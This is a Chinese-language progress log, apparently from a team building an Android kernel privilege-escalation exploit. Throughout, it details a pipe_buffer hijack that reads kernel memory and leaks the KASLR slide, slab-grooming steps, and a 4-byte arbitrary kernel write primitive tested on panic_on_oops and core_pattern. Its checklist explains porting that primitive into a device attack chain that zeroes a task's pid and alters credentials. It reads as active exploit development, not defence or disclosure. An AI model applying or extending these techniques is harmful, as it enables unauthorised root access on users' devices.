# 路线 B 进度（管道内核页读通道）

每行：`HH:MM 结论 日志名`

## 环境事实（先记下来，两条路线共用）

- 22:10 **`/tmp` 在 DSH 的 bash 沙箱里是每次调用新建的私有 tmpfs**（`bwrap --tmpfs /tmp`）。
  ⇒ `flock /tmp/gl-qemu.lock` 在两次 bash 调用之间**无法互斥**（每次 /tmp 都是空的，锁文件不存在）。
  用 workspace 里的锁（`work/diag/qemu.lock`）才有意义；仍需 lead 通知 capture 一起改。
- 22:10 QEMU 内核 `# CONFIG_TRANSPARENT_HUGEPAGE is not set`，`# CONFIG_DEVMEM is not set`，
  `# CONFIG_PROC_KCORE is not set`，`CONFIG_SLAB_FREELIST_RANDOM=y`，`CONFIG_MEMCG=y`（无 kmalloc-cg 缓存）。
- 22:10 计划 §3.2 的第二个 groom 不是唯一路：QEMU 里 `AF_PACKET` RX_RING 的
  `alloc_one_pg_vec_page()` 是 `__get_free_pages(order=3)`（32 KiB、线性映射、可被 pagemap 读出 PFN），
  `close(socket)` 时 `free_pages(...,3)` 直接把这块还给 buddy 的 order-3 链表头；
  而 `KALLOC 32k` 缓存是 order-3/1 对象（slab_order(32768)=3），
  所以 `F_SETPIPE_SZ(2 MiB)` 的 `kcalloc(512,40)=20480B` 会**确定性地**落在这块上，
  `pipe->bufs` 就等于我们已知的 KVA。⇒ 不需要 KernelSnitch/groom 就能拿到"已知地址的 pipe_buffer"。
  这条只在 QEMU root（CAP_NET_RAW + pagemap CAP_SYS_ADMIN + /dev/kmsg）下成立，设备上不可用。

## 22:33 QEMU 自证完成：管道读通道成立，slide 由内核页字节独立导出

日志 `work/logs/pipe-r2.log`（二进制 `work/diag/pipe/exploit/build/piperead`，
评测 180 s；本次 boot linear_base=`0xffffffee80000000`、dram=0x40000000、slide=`0x934800000`）。

```
[pipe] self blk=0xffffffeef76f8000 word0=0xffffffbfbbddbe00 want=同一值 MATCH
       off=0 len=4096 ops=0xffffff893dde6668  -> slide 0x934800000 (2MB aligned)
[pipe] empty_zero_page (0xffffffee82804000): ALL ZERO (read 4095 bytes)
[pipe] _text page (0xffffffee80080000): 4077/4095 bytes == Image[0:4095]
       （18 字节差异全在 0x894/0x8a0/0x8f0 等 initial-alternatives 补丁点：
        文件 1f 20 03 d5 (nop) -> 运行时 9f 40 00 ...，是启动期打补丁，不是读通道错）
[pipe] ashmem_misc.fops = 0xffffff893defded8 = link 0xffffff80096fded8 + slide
[pipe] ashmem_fops.open = 0xffffff893d320380 = link 0xffffff8008b20380 + slide
       -> slide 0x934800000，2MB 对齐
[pipe] /proc/kallsyms 交叉核对（仅验证用）：anon_pipe_buf_ops/ashmem_open/_text 三路 slide 全为 0x934800000
VERDICT: PIPE-READ-CHANNEL-OK
```

实现要点（全部在 `work/diag/pipe/`，未改 `exploit/`、未改 `notes/PLAN-*`）：
- 写原语用**项目自己的** `gl_write()`（`src/glstage.c` 原样，只把 `GL_SLOTS` 8→64：
  每次 gl_write 泄漏 2 个线程，8 个 futex 槽在 >8 次调用后会互相冲突）；
- `pipe->bufs` 地址（QEMU root 专用 bootstrap）：AF_PACKET RX_RING 32768B →
  `__get_free_pages(order=3)`；`/proc/self/pagemap`（CAP_SYS_ADMIN）拿 PFN；
  `/dev/kmsg` 的 `memory  :` 行拿线性基址；`close(socket)` 把 32KiB 还给 order-3 链表头；
  `F_SETPIPE_SZ(2MiB)` → `kcalloc(512,40)=20480` → kmalloc-32k（order-3/1 对象）**正好吃掉这块**，
  `pipe->bufs` = 已知 KVA，`buf[0].page` 在 +0。
  为了不让 pipe()/pipe_write 的 order-0/order-3 分配抢走这块：pipe 与 `write(4096)` 全部
  **在释放块之前**做好；释放后只允许 `F_SETPIPE_SZ`。最多 77/92 个候选块左右两侧都有人占住（不向上合并）。
- 重定向：`gl_write(fake_lock, fake_task, bufs_kva, PG(target_page))`；
  `read(fd, buf, 4095)`（**永远只读 4095，len=1 保留 ⇒ 不触发 `anon_pipe_buf_release`**）。
  假 lock/waiter 放在另 3 个 AF_PACKET 块里（KVA 已知、用户态 mmap 可写内容），
  布局照抄 `gl_build_page()`；fake task 用块内一页全 0。
- `PG(X) = VMEMMAP_START | ((X-PAGE_OFFSET)>>6)`，要求 X 4KiB 对齐、在 256 GiB 线性区内。

## 设备侧可行性（如实结论）

- ✅ 设备 uid 2000 可 `F_SETPIPE_SZ(1MiB)`（lead 实测）⇒ `kcalloc(256,40)=10240B` ⇒ kmalloc-16k
  ⇒ **order-3 slab / 2 个 16 KiB 对象**（`calculate_order(16384)`），故被 groom 掉的 32 KiB
  `mm_struct` slab 页可以被它收走，两块 bufs 数组恰好落在 `S+0`、`S+0x4000`，两个地址都写
  `PG(target)`、读哪条命中哪条 —— 不需要猜 SLAB_FREELIST_RANDOM 的顺序。
- ❌ 但没有"AF_PACKET+pagemap+/dev/kmsg"这套 root bootstrap；设备上唯一的已知地址来源仍是
  **KernelSnitch mm 泄漏 + groom（单块 5/7）**，而读通道需要**两块**同地址已知页：
  一块放 fake lock（AF_UNIX 32 KiB 载荷，设备已验），一块给 pipe bufs（上面所说）。
  ⇒ 需要**两个不同 slab 的 mm 泄漏（隔 ≥36 次 fork）并在同一次 groom 里两块都 discard**；
  按 5/7 单块估计两块同次 ≈ 0.5（未验证，需 capture/lead 在设备上量）。
- 另外真机"写原语"本身仍受 CURRENT-STATE §二（写阶段 4/4 panic，虽为旧偏移问题）约束；
  B 的上限 = P(两块同次 discard) × P(写原语不 panic) × P(pipe bufs 落在 S)。
- 因此 **B 的定位是"设备侧读回介质"，不是再拿一次 slide**；QEMU 只证明机制与算术。

## 22:50 第 1 步（双块同 groom 命中率）的结论：**这个量不是正确指标，改设计**

- 先给可用的实测（现有 QEMU 设备配置日志，不是新跑）：
  - `gl-unixprobeq-r20.log`：`mm_struct slabs 48 → 36`（一次 wave drain 丢 **12** 块）；
  - `gl-unixprobeq-r32.log`：`61 → 51`（丢 10 块）；
  - 即"一次 drain 成批丢 10~12 个 order-3 slab"是常态 ⇒ **同批丢弃是相关的，不是独立概率相乘**。
- 但**不能**用"两块同一次 groom"的方案，原因是**地址归属互换**：
  两块同批 discard 后都在 order-3 空闲链表上，无法知道谁在链头 ⇒ AF_UNIX 载荷（指针按 S1
  构造）与 pipe 的 kmalloc-16k slab 可能落在对方的块上。一旦互换，`gl_write` 把 pipe bufs
  数组当 `struct rt_mutex` 解引用，`BUG_ON(w->lock != lock)`
  （`kernel/locking/rtmutex_common.h:69`）⇒ **panic**。消除歧义需要在任何写之前"读"，而读又
  依赖写 ⇒ 死锁；设备上逐页 oracle（pagemap/kpageflags）都被拒（EVIDENCE §六 R38/R39）。
  ⇒ **改设计为两段串行 groom**（`work/diag/pipe/DEVICE-PLAN-B.md` §1），每段 discard 后立即
  回收，归属确定；代价 ≈ (5/7)² ≈ **0.49**。
- 关键改进（让串行方案的"回收"几乎必中）：一段 groom 成批丢 10~12 块，所以回收时
  **不需要猜哪次分配命中**——AF_UNIX 报文雨 256 条 / pipe resize ≥16 条会把整批空闲块依次
  吃掉，目标块必被吃到；S2 专用于 pipe，其 kmalloc-16k slab 的**两个 16 KiB 对象都是 pipe
  bufs**，`S2+0` 与 `S2+0x4000` 都写 `PG(S1)`，读哪条命中哪条，不存在互换。
- 下一步（主工作）：在 QEMU 设备配置（`GL_NO_SHRINK + GL_FIXED_GEOM + AF_UNIX`）里把
  "两段 groom + pipe 回收 + 重定向 + read 回显"串成一个二进制，先只做到"读出 slide"。

## 23:05 源码核对：AF_UNIX `MSG_PEEK` 之后 skb 与 order-3 页是否仍存活（给 A 的 drain 方案）

结论：**PEEK 不消费、不动页引用，页只随 skb 释放而释放；只要进程常驻、socketpair 两端都保持打开、命中的报文不被消费，那个 order-3 页就一直有效** —— 捕获之后可以继续用同一页做后续 5 笔写。

证据链（源码 `build/Code_Opensource/kernel/`）：

1. **PEEK 只加/减 skb 的临时引用，不增加页引用**
   - `net/core/datagram.c:183-205` `__skb_try_recv_from_queue()`：`if (flags & MSG_PEEK) { ... *peeked = 1; refcount_inc(&skb->users); }`，**不 `__skb_unlink`**；
   - `net/unix/af_unix.c:2238` 无条件 `skb_free_datagram(sk, skb)`；`net/core/datagram.c:329-333` 它是 `consume_skb(skb)`；`net/core/skbuff.c:710-717` `consume_skb` 在 `skb_unref()` 为假时直接返回 ⇒ PEEK 后 users 2→1（队列那一份还在），**skb 与 head 都不释放**。
   - 页（`skb->head`，即 32448B 的 kmalloc_large order-3 块）在 `skb_release_data()`→`skb_free_head()`→`kfree(head)`（`net/core/skbuff.c:558-586`）里才释放，即**只随 skb 的最后一个引用释放**。

2. **PEEK 是每 socket 的游标，会前进**
   - `net/unix/af_unix.c:2225` `sk_peek_offset_fwd(sk, size)`；`include/net/sock.h:586-608`：`sk_peek_off += size`。没命中就"逐报文前进"必须一次 PEEK **整个报文长度**（32448），否则下一次还在同一报文里；非 PEEK 的 `recv` 会 `sk_peek_offset_bwd(sk, skb->len)` 把游标回退。
   - `size < skb->len-skip` 时只拷 `size` 字节并置 `MSG_TRUNC`（`af_unix.c:2181-2196`），报文其余部分不动。

3. **页被释放的精确条件**（三条，全部要求 skb 最后引用消失）：
   - (a) **消费命中的那条报文**（非 PEEK `recv`：`__skb_unlink` + `consume_skb` 1→0）；
   - (b) `unix_dgram_disconnected()`（`net/unix/af_unix.c:469-472`）里的 `skb_queue_purge(&sk->sk_receive_queue)`：**对端 socket 断开/关闭**时触发（`af_unix.c:1205/1791`）；
   - (c) `unix_sock_destructor()`（`af_unix.c:487-490`）purge：socket 被 close/进程退出时。
   ⇒ 只要进程常驻 `pause()`、**socketpair 两端 fd 都不关**、命中报文不 `recv` 消费，页不会释放。
   另外 `SOCK_RCVTSTAMP`/SCM_RIGHTS 与 PEEK 交互与本方案无关（我们不发时间戳/fd；`scm_recv()` 在 PEEK 时只 `scm_fp_dup`，不消费）。

4. 对 drain 方案的两个实操提醒：
   - 命中后**别关发送端**也**别关接收端**（(b) 是"对端关闭"就会 purge 接收队列，不只是自己 close）；
   - 页不被 `skb_copy_datagram_msg`（PEEK 拷贝）改动，捕获写进去的 `sched_class` 可以在之后任意 PEEK 读回。

## 23:00 两段 groom 设备版：首个 QEMU 运行在 **stage1 的既有 2/7 失败模式**上 panic

- 二进制：`work/diag/pipe/exploit/build/ghostlock-pipestage`（设备配置 + `-DGL_PIPESTAGE`；
  stage1 正常 groom → AF_UNIX 4096 条 order-3 载荷 → probe 写验证 → exec stage2 再 groom →
  16×`F_SETPIPE_SZ(1MiB)` 回收 S2 → 两笔重定向写 → `read(4095)` 取 `ops` → slide）。
- 日志 `work/logs/pipe-dev-r1.log`：stage1 的 groom 与 4096 条 tight spray 都正常
  （`target_page=0xffffffdce9da0000 slot=23/36`、`order3 free 156→27`），随后
  **probe 写验证阶段** `Unable to handle kernel NULL pointer dereference at virtual address 00000038`
  → panic。`0x38` 正是 `rt_mutex_waiter->lock`，即"假锁页不是我们回收到的页"这一既知的
  **reclaim miss（设备配置单段 5/7 里的那 2/7）**，不是两段设计的问题。
- 按 lead 指示**暂停这条线的投入**（等 A 的 drain 结论）；设备版代码已就位，A 失败时可重跑
  （每次 ≈15–20 min，单段命中概率另计）。
- ⚠️ 本次运行的 `timeout 1200` 子进程可能仍持有 `work/diag/qemu.lock` 的 fd（panic 后挂住），
  锁要到 23:07 左右自动释放；capture 若在这之前启动会**阻塞等待**（不会 OOM）。

## 08:35 字节写后端 `gl_bytezero()` 已实现并在 QEMU 验证通过（BYTEZERO-OK）

日志 `work/logs/bz-r2.log`（二进制 `work/diag/pipe/exploit/build/bztest`；实现
`work/diag/pipe/exploit/src/glstage.c`，接口 `include/glstage.h`）。**5/5 通过、无 panic**：

```
test1 bytezero(lin(panic_on_oops),7) rc=0 read=7 OK
test2 gl_write(lin(core_pattern), ring_kva+0x41) rc=0 read=9 OK   # 主写原语在 bytezero 之后仍可用
test3 bytezero(lin(panic_on_oops),0) rc=0 read=0 OK              # bytezero 在主写之后仍可用
test4 bytezero(lin(core_pattern),'ABCD') rc=0 read=9 OK          # 可重复
test5 restore core_pattern="core" rc=0/0 read=5 OK
bytezero remaining=36   VERDICT: BYTEZERO-OK
```

### 接口（strong symbol，覆盖 A 留的 weak stub）

```c
int gl_bytezero_init(uint64_t bufs_kva, int pipe_write_fd, unsigned pipe_buffers,
                     int hwlog_fd, const uint64_t *locks, int n_locks,
                     uint64_t fake_task);
int gl_bytezero(uint64_t addr, uint32_t value);   /* 写 4 字节，可反复调用 */
int gl_bytezero_remaining(void);
```

### 机理（fs/pipe.c:395-419，本内核 anon_pipe_buf_ops.can_merge=1）
每次 `gl_bytezero`：
1. `write(fd, 4096B)` → 追加一个**满** buffer（`chars = 4096&4095 == 0`，merge 分支被跳过）；
2. `write(fd, off = addr&0xfff)` → 慢路径追加 buffer，`offset=0,len=off`（即 merge 目标 = off）；
3. 用**主写原语**把 `bufs + (nrbufs-1)*40` 的 `page` 改成 `PG(addr & ~0xfff)`；
4. `write(fd, &value, 4)` → merge 分支 `copy_page_from_iter(page, off, 4)` 把 4 字节写到目标。
每次消耗 **2 个 pipe buffer 条目 + 1 对 fake lock/waiter + 1 次 gl_write**；不消耗、不 close。
512 条目的 pipe（2 MiB）可支持 255 次；1 MiB pipe（256 条目）127 次。

### 设备整合注意（务必转给 capture）
1. **`addr` 必须是直接映射（linear）地址**：`PG()`/`page_to_virt()` 只对线性区成立。
   `task+0x5F8` 来自 boot_id oracle / 泄漏，本身就是 linear 地址 ✓。
   若是内核镜像里的全局量，要换成它的 linear alias（= `__va(dram)+(pa-dram)`，需要物理基址，
   设备上通常拿不到——但本用途不需要）。
2. **页内偏移限制**：`addr & 0xfff ∈ [1,4092]`（pid 字段 0x5F8 ✓）。
3. **fake lock 对要够**：pid=0 这一笔是第 6 次 gl_write（capture 现有 5 笔 + 这 1 笔）
   ⇒ `gl_build_page()` 的 `GL_PAIR_COUNT` 需要从 5 提到 ≥6（本轮 QEMU 测试用了 41 对）。
4. **arm 只需一块已知地址的 pipe bufs 页**：设备上就是第二段 groom 的 S2（1 MiB pipe →
   kmalloc-16k order-3 slab 的两个 16 KiB 对象），一条 pipe 就够 100+ 次 bytezero，
   不需要两条都留作 bytezero（另一条可空着）。
5. 命中后永不 close/退出：buf 的 page 已指向内核页，`free_pipe_info()` 会 `put_page()` 内核页。

## 08:50 给 capture 的可复制清单（gl_bytezero 移植）

### A. 要复制的代码（只复制这一块，别整文件复制）

来源 `work/diag/pipe/exploit/src/glstage.c`，一整段以
`/* ---- byte-granular write backend: pipe_write() merge branch ------------` 开头、
到 `int gl_bytezero(uint64_t addr, uint32_t value) { ... }` 结束。它包含：

| 名字 | 说明 |
|---|---|
| `#define GL_BZ_PAGE_OFFSET / GL_BZ_VMEMMAP / GL_BZ_MAX_LOCKS` | 3 个宏 |
| `static struct { ... } g_bz;` | 后端状态（bufs/locks/pipe fd/计数），唯一 |
| `static uint64_t bz_pg(uint64_t va)` | linear VA → `struct page *`（`VMEMMAP|((va-PAGE_OFFSET)>>6)`） |
| `gl_bytezero_init()` | 一次性 arm |
| `gl_bytezero_remaining()` | 余量（按 lock 对与 buffer 条目取小） |
| `gl_bytezero()` | 4 字节写，可反复调用（strong symbol，覆盖 weak stub） |

接口声明复制 `work/diag/pipe/exploit/include/glstage.h` 里
`gl_bytezero_init / gl_bytezero / gl_bytezero_remaining` 三个原型 + 注释块。

**不要**复制我们为 QEMU 测试顺手改的 `GL_SLOTS 8→64`（那是 piperead/bztest 跑很多次用的；
设备链 6 次写用 8 足够），也不要带 `bztest.c`/`piperead.c`。

### B. 依赖的已有符号

- **`gl_write(fake_lock, fake_task, target, value, hwlog_fd, verbose)`**：项目主写原语（你
  `exploit/src/glstage.c` 里已有）。bytezero 每次调用它 **1 次**。
- libc `write()` / `memset` / `memcpy`：`<unistd.h>`/`<string.h>`（glstage.c 已 include）。
- 不需要 `spray_sockets`、`ksnitch`、`gl_build_page`（它们只负责"产生 S1/S2"，是外部步骤）。

### C. `gl_bytezero_init()` 的参数在设备链路里对应什么

| 参数 | 设备链路里的来源 |
|---|---|
| `bufs_kva` | 第二段 groom 丢弃 S2 后，对 1 MiB pipe 做 `F_SETPIPE_SZ(1 MiB)` ⇒ `kcalloc(256,40)=10240B` ⇒ kmalloc-16k（order-3 slab，2×16 KiB 对象）落在 S2 上 ⇒ **`pipe->bufs` = `S2+0` 或 `S2+0x4000`**（哪条 pipe 拿哪个由 `SLAB_FREELIST_RANDOM` 决定，不可预测） |
| `pipe_write_fd` | 那条 pipe 的写端 `pipefd[1]`；读端 `pipefd[0]` 也必须一直开着 |
| `pipe_buffers` | `F_SETPIPE_SZ(1 MiB)` ⇒ **256**（2 MiB 则 512） |
| `hwlog_fd` | 与主写原语同一个 `/dev/hwlog_exception` fd（uid drop 前打开的那个） |
| `locks[]` | S1 载荷里的 fake lock 地址：`S1 + GL_HDR + GL_PAIR_BASE + i*GL_PAIR_STRIDE`，AF_UNIX 时 `GL_HDR=0` ⇒ **`S1 + 0x400 + i*0x100`**。cred 链用 pair 0..4，bytezero 用 **pair 5**（即 `{S1+0x900}`）；`GL_PAIR_COUNT` 需 ≥6 |
| `n_locks` | 预留的 spare pair 数（设备只需要 1，建议 `GL_PAIR_COUNT=8` 留 3 个 spare） |
| `fake_task` | 与 `gl_write` 用的同一个 `g_gl_page.task` = `S1 + 0x1000`（GL_CHAIN_PROBE 的页内零 fake task） |

### D. S2 两个候选地址怎么处理（重要）

1. 对**两条** 1 MiB pipe 都做 `F_SETPIPE_SZ`（把 S2 的两个 16 KiB 对象都占成 pipe bufs，
   这样"另一条 pipe 的未用 entry"被误写也无害）。
2. 先按 `bufs_kva = S2 + 0` arm 并 `gl_bytezero(task+0x5F8, 0)`；判据：读 `/proc/<pid>/stat`
   第 1 个字段（Pid）是否变成 **0**（task->pid=0 会反映到 stat）。命中即成功。
3. 未命中 ⇒ 用另一候选 `S2 + 0x4000` 重新 `gl_bytezero_init`（多消耗 1 对 lock + 2 条目，
   无破坏：错的那次只是把另一条 pipe 的**未使用** entry 的 page 字段改成 vmemmap 指针）。
4. 之后这条 pipe 永不 close/读；进程常驻。

### E. 次数预算（设备侧数字）

- **条目上限：`pipe_buffers/2`**。1 MiB pipe（256 条目）⇒ **128 次** `gl_bytezero`；
  2 MiB（512 条目）⇒ 256 次（已用公式逐次模拟确认：每次调用占 2 个慢路径条目，
  `nrbufs` 到 256/512 时 `gl_bytezero_remaining()` 归零）。
- **真正的瓶颈是 fake lock 对**：每次 bytezero 要 1 对。`GL_PAIR_COUNT=6` 且 cred 链用 5 对
  时只剩 **1 次**；要余量就把 `GL_PAIR_COUNT` 提到 8（每对 0x100 B，32 KiB 载荷放得下）。
- 内存代价：每次调用额外分配 2 个 order-0 数据页（4 KiB），1 MiB pipe 跑满 128 次 ≈ 1 MiB。
